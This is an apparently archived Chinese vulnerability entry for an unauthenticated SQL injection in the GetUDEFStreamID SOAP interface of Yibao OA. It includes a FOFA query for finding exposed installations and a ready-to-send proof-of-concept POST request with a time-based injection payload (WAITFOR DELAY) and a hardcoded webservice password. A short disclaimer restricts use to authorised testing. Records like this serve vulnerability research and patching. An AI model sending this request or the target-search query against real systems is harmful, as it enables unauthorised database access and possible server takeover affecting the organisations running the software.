---
title: 易宝OA-GetUDEFStreamID存在SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 易宝
product: 易宝OA
published: '2024-12-14'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-8592.html
biupoc_url: https://poc.biu.life/ti/uqoxjZUAYG-VfOUGqz6kZxo_aRPYZcSFB3ooZej39jT0aQdSUdMhTpOVByxHHhgUxtG__s7LsTZ49ZR2v0k3YIP47VuVS44L
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%98%93%E5%AE%9DOA/%E6%98%93%E5%AE%9DOA-GetUDEFStreamID%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2024-8592.html
- https://cn-sec.com/archives/3556289.html
- https://cn-sec.com/archives/3478167.html
- https://www.secevery.com/toBugInfo?id=1872242181404409857
---

# 易宝OA-GetUDEFStreamID存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/uqoxjZUAYG-VfOUGqz6kZxo_aRPYZcSFB3ooZej39jT0aQdSUdMhTpOVByxHHhgUxtG__s7LsTZ49ZR2v0k3YIP47VuVS44L) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：易宝OA
- **收录日期**：2024-12-14
- **PoC 状态**：Public

## 描述

深圳市顶讯网络科技有限公司旗下易宝OA是一款功能非常全面的移动办公软件。易宝OA GetUDEFStreamID接口存在SQL注入漏洞，未经身份验证的恶意攻击者利用 SQL 注入漏洞获取数据库中的信息，攻击者甚至可以在高权限下向服务器写入命令，进一步获取服务器系统权限。

## PoC

```http
## 易宝OA-GetUDEFStreamID存在SQL注入漏洞



易宝OA GetUDEFStreamID 接口存在SQL注入漏洞，未经身份验证的恶意攻击者利用 SQL 注入漏洞获取数据库中的信息，攻击者甚至可以在高权限下向服务器写入命令，进一步获取服务器系统权限。





## fofa



```yaml

app="顶讯科技-易宝OA系统"

```



## poc



```java

POST /WebService/BasicService.asmx HTTP/1.1

Host: 

Content-Type: text/xml; charset=utf-8

Content-Length: length

SOAPAction: "http://tempuri.org/GetUDEFStreamID"



<?xml version="1.0" encoding="utf-8"?>

<soap:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">

  <soap:Body>

    <GetUDEFStreamID xmlns="http://tempuri.org/">

      <tableName>';WAITFOR DELAY '0:0:5'--</tableName>

      <webservicePassword>{ac80457b-368d-4062-b2dd-ae4d490e1c4b}</webservicePassword>

    </GetUDEFStreamID>

  </soap:Body>

</soap:Envelope>

```
```

独立文件：[`pocs/2024/2024_易宝oa-getudefstreamid存在sql注入漏洞.http`](../../pocs/2024/2024_易宝oa-getudefstreamid存在sql注入漏洞.http)


## 参考链接

- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%98%93%E5%AE%9DOA/%E6%98%93%E5%AE%9DOA-GetUDEFStreamID%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2024-8592.html
- https://cn-sec.com/archives/3556289.html
- https://cn-sec.com/archives/3478167.html
- https://www.secevery.com/toBugInfo?id=1872242181404409857
